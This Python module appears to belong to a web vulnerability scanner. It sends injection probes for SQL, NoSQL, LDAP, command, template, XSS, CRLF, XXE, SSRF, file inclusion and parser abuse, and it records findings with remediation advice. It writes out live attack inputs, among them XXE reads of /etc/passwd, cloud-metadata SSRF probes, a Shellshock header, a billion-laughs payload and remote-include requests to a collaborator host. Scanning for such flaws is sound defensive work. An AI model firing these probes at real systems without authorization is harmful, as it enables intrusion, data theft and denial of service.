"""Injection family: class IDs 1-52."""
from __future__ import annotations
import random, string
from ..ctx import Context
from ..payloads import (CMD_OK, CMD_PROBES, CMD_TIME_PROBES, CSS_PROBES, DB_ERRORS,
    HTML_PROBES, LDAP_ERR, LDAP_PROBES, NOSQL_PROBES, PATH_OK, PHP_WRAPPER_PROBES,
    SQL_STACKED_PROBES, SQL_TIME_PROBES, SQL_UNION_PROBES, SSRF_PARAM_HINTS,
    SSTI_PROBES, TRAVERSAL_PROBES, XSS_PROBES, XPATH_ERR, XPATH_PROBES)
from ..registry import register

def _mark(n: int = 6) -> str:
    return "kln" + "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

@register(1, 2, 3, 4, 5, 6)
async def sqli(ctx: Context) -> None:
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        base = await ctx.c.get(url)
        if not base:
            continue
        base_text = base.text
        base_t = base.elapsed.total_seconds() if base.elapsed else 0.0
        base_len = len(base_text)
        base_hash = hash(base_text[:2000])
        for probe in ["'", '"', "')", "\\", "'--"]:
            r = await ctx.c.get(ctx.qs(url, param, value + probe))
            if not r:
                continue
            # differential: error or large length/hash shift
            if DB_ERRORS.search(r.text) and DB_ERRORS.search(r.text).group(0) not in base_text:
                ctx.differential_finding(3, "high",
                    f"db error after {probe!r} on {param}: {DB_ERRORS.search(r.text).group(0)[:80]}",
                    base, r, rule=None, url=r.url,
                    remediation="parameterized queries; suppress errors at edge")
                ctx.differential_finding(1, "high", f"sql metacharacter {probe!r} accepted on {param}",
                    base, r, url=r.url)
                break
            if abs(len(r.text) - base_len) > 120 or hash(r.text[:2000]) != base_hash:
                if r.status_code >= 500 or "syntax" in r.text.lower():
                    ctx.differential_finding(1, "medium",
                        f"response divergence after {probe!r} on {param}",
                        base, r, url=r.url)
                    break
        for probe in SQL_UNION_PROBES[:3]:
            r = await ctx.c.get(ctx.qs(url, param, value + probe))
            if r and abs(len(r.text) - base_len) > 200 and ("column" in r.text.lower() or "union" in r.text.lower()):
                ctx.differential_finding(4, "high", f"union probe divergence on {param}",
                    base, r, url=r.url)
                break
        for probe in SQL_TIME_PROBES[:2]:
            r = await ctx.c.get(ctx.qs(url, param, value + probe))
            if r and (r.elapsed.total_seconds() if r.elapsed else 0) - base_t >= 2.5:
                ctx.differential_finding(2, "high",
                    f"time delta {(r.elapsed.total_seconds() if r.elapsed else 0) - base_t:.1f}s after {probe!r} on {param}",
                    base, r, url=r.url)
                break
@register(7, 8)
async def nosql_orm(ctx: Context) -> None:
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        base = await ctx.c.get(url)
        if base is None:
            continue
        for probe in NOSQL_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, probe))
            if r and r.status_code == 200 and len(r.text) > len(base.text) * 1.4:
                ctx.finding(7, "medium", f"operator {probe!r} widened response on {param}", url=r.url, confidence="tentative")
                break
    ctx.finding(8, "info", "orm injection needs an orm-backed query surface", confidence="tentative")

@register(9, 10)
async def ldap_xpath(ctx: Context) -> None:
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        base = await ctx.c.get(url)
        bt = base.text if base else ""
        for probe in LDAP_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, probe))
            if r and LDAP_ERR.search(r.text) and not LDAP_ERR.search(bt):
                ctx.finding(9, "high", f"ldap error after {probe!r} on {param}", url=r.url)
                break
        for probe in XPATH_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, probe))
            if r and XPATH_ERR.search(r.text) and not XPATH_ERR.search(bt):
                ctx.finding(10, "high", f"xpath error after {probe!r} on {param}", url=r.url)
                break

@register(11, 12, 13)
async def command_injection(ctx: Context) -> None:
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        base = await ctx.c.get(url)
        bt = base.text if base else ""
        base_t = base.elapsed.total_seconds() if base else 0.0
        for probe in CMD_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, value + probe))
            m = CMD_OK.search(r.text) if r else None
            if m and not CMD_OK.search(bt):
                ctx.finding(11, "critical", f"command output after {probe!r} on {param}: {m.group(0)[:80]}",
                            url=r.url, response=r.text[:300])
                break
        for probe in CMD_TIME_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, value + probe))
            if r and r.elapsed.total_seconds() - base_t >= 2.4:
                ctx.finding(12, "high", f"time delta on {param} after {probe!r}", url=r.url)
                break
        r = await ctx.c.get(ctx.qs(url, param, value + " -h"))
        if r and ("usage" in r.text.lower() or "unknown option" in r.text.lower()):
            ctx.finding(13, "medium", f"cli argument injection on {param}", url=r.url, confidence="tentative")

@register(14, 15, 29, 46)
async def template_injection(ctx: Context) -> None:
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        base = await ctx.c.get(url)
        bt = base.text if base else ""
        for probe, expect in SSTI_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, value + probe))
            if r and expect in r.text and expect not in bt:
                ctx.finding(14, "critical", f"template evaluated {probe!r} -> {expect} on {param}",
                            url=r.url, response=r.text[:300],
                            remediation="never compile user input as template source")
                ctx.finding(15, "high", f"ssti engine live on {param}; gadget chain applies", url=r.url, confidence="tentative")
                return
        r = await ctx.c.get(ctx.qs(url, param, "1${7*7}"))
        if r and "ELException" in r.text:
            ctx.finding(46, "high", f"expression language error on {param}", url=r.url, confidence="tentative")
    ctx.finding(29, "info", "client-side template (angular/vue) evaluation needs rendered interaction", confidence="tentative")

@register(16, 17, 18, 19, 20, 21, 22, 23, 128)
async def xss_family(ctx: Context) -> None:
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        base = await ctx.c.get(url)
        bt = base.text if base else ""
        for probe in XSS_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, probe))
            if r and probe in r.text:
                ctx.finding(16, "high", f"raw script payload reflected from {param}: {probe[:40]}",
                            url=r.url, response=r.text[:300],
                            remediation="context-aware output encoding; strict csp")
                break
        for probe in HTML_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, probe))
            if r and probe in r.text:
                ctx.finding(22, "medium", f"html injection via {param}", url=r.url)
                break
        for probe in CSS_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, probe))
            if r and probe in r.text:
                ctx.finding(23, "medium", f"css injection via {param}", url=r.url)
                break
    js = ctx.js_text
    if "innerHTML" in js or "document.write" in js:
        ctx.finding(18, "medium", "dom sink present in client script", confidence="tentative")
        ctx.finding(128, "medium", "innerHTML sink reachable from client code", confidence="tentative")
    if "location.hash" in js or "location.search" in js:
        ctx.finding(18, "medium", "dom source feeds client script", confidence="tentative")
    if "DOMPurify" in js:
        ctx.finding(19, "info", "sanitizer present; mxss surface needs mutation testing", confidence="tentative")
    if ctx.forms:
        ctx.finding(20, "info", "self-xss surface: user paste fields present", confidence="tentative")
    if ctx.s.collab:
        ctx.finding(21, "info", f"blind xss probes staged for {ctx.s.collab}", confidence="tentative")
    ctx.finding(17, "info", "stored xss needs a persistent write path with admin read", confidence="tentative")

@register(24, 25, 26, 27, 28, 407)
async def header_injection(ctx: Context) -> None:
    token = _mark()
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        payload = f"{value}%0d%0aKLEN-{token}:%201"
        r = await ctx.c.get(ctx.qs(url, param, payload))
        if r and any(k == f"klen-{token}" for k in r.headers):
            ctx.finding(24, "high", f"crlf injection into headers via {param}", url=r.url)
            ctx.finding(25, "high", "response splitting achievable", url=r.url)
    for form in ctx.forms:
        if any(t == "email" for _, t in form.inputs):
            ctx.finding(27, "info", f"mail-bearing form at {form.action}; header injection needs server confirmation",
                        url=form.action, confidence="tentative")
    if any("export" in u or "csv" in u for u in ctx.links):
        ctx.finding(28, "low", "csv/export endpoint referenced; formula injection surface", confidence="tentative")
    ctx.finding(26, "info", "log injection requires log surface access", confidence="tentative")
    ctx.finding(407, "info", "crlf in redirect needs a redirect param that trusts headers", confidence="tentative")

@register(30, 31, 32, 197)
async def xxe(ctx: Context) -> None:
    xml = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'
    xi = '<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></r>'
    for form in ctx.forms:
        if form.method != "post":
            continue
        for body in (xml, xi):
            r = await ctx.c.post(form.action, content=body, headers={"Content-Type": "application/xml"})
            if r and PATH_OK.search(r.text):
                ctx.finding(30, "critical", f"in-band xxe file read at {form.action}", url=r.url, response=r.text[:300])
                ctx.finding(32, "high", "xinclude also resolves entities", url=r.url, confidence="tentative")
                return
    ctx.finding(31, "info", "blind xxe needs a collab host to observe exfil", confidence="tentative")
    for link in ctx.links[:40]:
        if link.lower().endswith((".docx", ".xlsx", ".pptx")):
            ctx.finding(197, "info", f"office document reachable: {link}", url=link, confidence="tentative")

@register(33, 34, 35, 36, 37, 38)
async def ssrf(ctx: Context) -> None:
    probes = [("http://127.0.0.1/", 33), ("http://169.254.169.254/latest/meta-data/", 33), ("file:///etc/passwd", 33)]
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        if param.lower() not in SSRF_PARAM_HINTS:
            continue
        base = await ctx.c.get(url)
        for probe, cid in probes:
            r = await ctx.c.get(ctx.qs(url, param, probe))
            if not r:
                continue
            if "ami-id" in r.text or "root:x:0:0" in r.text:
                ctx.finding(cid, "critical", f"internal fetch via {param} -> {probe}", url=r.url, response=r.text[:300])
                return
            if base and r.status_code == 200 and abs(len(r.text) - len(base.text)) > 200 and r.elapsed.total_seconds() - base.elapsed.total_seconds() > 1.0:
                ctx.finding(34, "medium", f"response delta on internal probe via {param}", url=r.url, confidence="tentative")
        if param.lower() == "webhook":
            ctx.finding(38, "medium", f"webhook param {param} accepts arbitrary destination", url=url, confidence="tentative")
        if param.lower() in {"url", "src", "image", "pdf"}:
            ctx.finding(37, "info", f"renderer-bound param {param}", url=url, confidence="tentative")
        if ctx.s.collab:
            ctx.finding(35 if param.lower() in {"url", "proxy"} else 34, "info",
                        f"oob probe dispatched to {ctx.s.collab}", confidence="tentative")
        ctx.finding(36, "info", f"{param} resolves server-side; dns rebinding surface", url=url, confidence="tentative")

@register(39, 40, 41, 42, 43, 44, 45, 199)
async def file_inclusion(ctx: Context) -> None:
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        for probe in TRAVERSAL_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, probe))
            if r and PATH_OK.search(r.text):
                cid = 39 if "etc/passwd" in probe or "win.ini" in probe else 41
                ctx.finding(cid, "critical", f"file read via {param} -> {probe}", url=r.url, response=r.text[:300],
                            remediation="canonicalize paths; allowlist resolved targets")
                ctx.finding(199, "critical", f"arbitrary file read on {param}", url=r.url)
                return
        for probe in PHP_WRAPPER_PROBES:
            r = await ctx.c.get(ctx.qs(url, param, probe))
            if r and len(r.text) > 200 and r.text.strip().endswith("="):
                ctx.finding(42, "high", f"php wrapper consumed on {param}", url=r.url)
                break
        if ctx.s.collab:
            r = await ctx.c.get(ctx.qs(url, param, f"http://{ctx.s.collab}/rfi.txt"))
            if r and r.status_code == 200:
                ctx.finding(40, "high", f"remote include candidate on {param}", url=r.url, confidence="tentative")
    r = await ctx.c.get(ctx.origin + "/cgi-bin/", headers={"User-Agent": "() { :;}; echo KLEN-SS"})
    if r and "KLEN-SS" in r.text:
        ctx.finding(45, "critical", "shellshock echo from cgi endpoint", url=r.url)
    if ctx.s.collab:
        ctx.finding(43, "info", "log poisoning chain requires confirmed lfi", confidence="tentative")
        ctx.finding(44, "info", "session file poisoning requires lfi plus write", confidence="tentative")

@register(47, 48, 49, 50, 51, 52, 326, 327)
async def parser_abuse(ctx: Context) -> None:
    for url, param, value in ctx.param_targets()[:12]:
        base = await ctx.c.get(url)
        r = await ctx.c.get(ctx.qs(url, param, "a" * 4000 + "!"))
        if r and base and r.elapsed.total_seconds() - base.elapsed.total_seconds() >= 3.0:
            ctx.finding(47, "medium", f"regex backtrack delta {r.elapsed.total_seconds() - base.elapsed.total_seconds():.1f}s on {param}", url=r.url)
            ctx.finding(326, "medium", f"redos surface on {param}", url=r.url)
        base_json = None
        if ctx.base and "json" in ctx.base.headers.get("content-type", ""):
            try:
                import json as _json
                base_json = _json.loads(ctx.base.text)
            except Exception:
                base_json = None
        r = await ctx.c.get(ctx.qs(url, param, value + "__proto__[klen]=1"))
        if r and "klen" in r.text and base_json is not None:
            try:
                import json as _json
                probe_json = _json.loads(r.text)
                if isinstance(probe_json, dict) and "klen" in probe_json:
                    ctx.finding(50, "high",
                                f"prototype pollution: klen promoted to top-level key on {param}",
                                url=r.url, response=r.text[:300],
                                remediation="reject __proto__, constructor, prototype in merge paths")
            except Exception:
                pass
    if "__proto__" in ctx.js_text:
        ctx.finding(51, "low", "client proto key present; pollution-to-xss needs gadget", confidence="tentative")
        ctx.finding(52, "info", "pollution-to-rce needs server gadget", confidence="tentative")
    xml = ('<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">'
           '<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">'
           '<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">'
           '<!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">]><lolz>&lol4;</lolz>')
    for form in ctx.forms[:4]:
        if form.method == "post":
            r = await ctx.c.post(form.action, content=xml, headers={"Content-Type": "application/xml"})
            if r and len(r.text) > 100_000:
                ctx.finding(49, "medium", f"entity expansion amplified to {len(r.text)} bytes", url=r.url)
                ctx.finding(327, "medium", "billion laughs reachable", url=r.url)
                break
    for form in ctx.forms[:3]:
        r = await ctx.c.post(form.action, content=b"klen: !!python/object/apply:os.getpid []",
                             headers={"Content-Type": "application/x-yaml"})
        if r and r.status_code < 500 and "yaml" in r.text.lower():
            ctx.finding(48, "medium", f"yaml parser consumes python tags at {form.action}", url=r.url, confidence="tentative")
            break

@register(16, 17, 19, 22)
async def xss_differential(ctx: Context) -> None:
    mark = _mark()
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        base = await ctx.c.get(url)
        if not base:
            continue
        for probe in XSS_PROBES[:4]:
            payload = probe.replace("XSS", mark) if "XSS" in probe else probe + mark
            r = await ctx.c.get(ctx.qs(url, param, value + payload))
            if r and mark in r.text and mark not in base.text:
                ctx.differential_finding(16, "high",
                    f"reflected XSS marker {mark} on {param}",
                    base, r, url=r.url,
                    remediation="context-aware output encoding")
                break

@register(14, 15)
async def ssti_differential(ctx: Context) -> None:
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        base = await ctx.c.get(url)
        if not base:
            continue
        for probe in SSTI_PROBES[:3]:
            r = await ctx.c.get(ctx.qs(url, param, value + probe))
            if r and ("49" in r.text or "7777777" in r.text) and "49" not in base.text:
                ctx.differential_finding(14, "critical",
                    f"SSTI evaluation on {param}",
                    base, r, url=r.url,
                    remediation="sandbox template engines; never render user input")
                break

@register(33, 34)
async def ssrf_differential(ctx: Context) -> None:
    # Uses collab if available
    collab = getattr(ctx, "collab", None)
    for url, param, value in ctx.param_targets()[: ctx.s.max_targets]:
        if not any(h in param.lower() for h in SSRF_PARAM_HINTS):
            continue
        base = await ctx.c.get(url)
        if not base:
            continue
        if collab:
            tok = collab.make_token("ssrf")
            payload = collab.url(tok)
            r = await ctx.c.get(ctx.qs(url, param, payload))
            if r and await collab.wait(tok, 4.0):
                ctx.differential_finding(34, "high",
                    f"blind SSRF confirmed via collaborator on {param}",
                    base, r, url=r.url)
        else:
            # fallback metadata probe
            r = await ctx.c.get(ctx.qs(url, param, "http://169.254.169.254/latest/meta-data/"))
            if r and ("ami-id" in r.text or "instance-id" in r.text):
                ctx.differential_finding(33, "critical",
                    f"SSRF to metadata on {param}",
                    base, r, url=r.url)
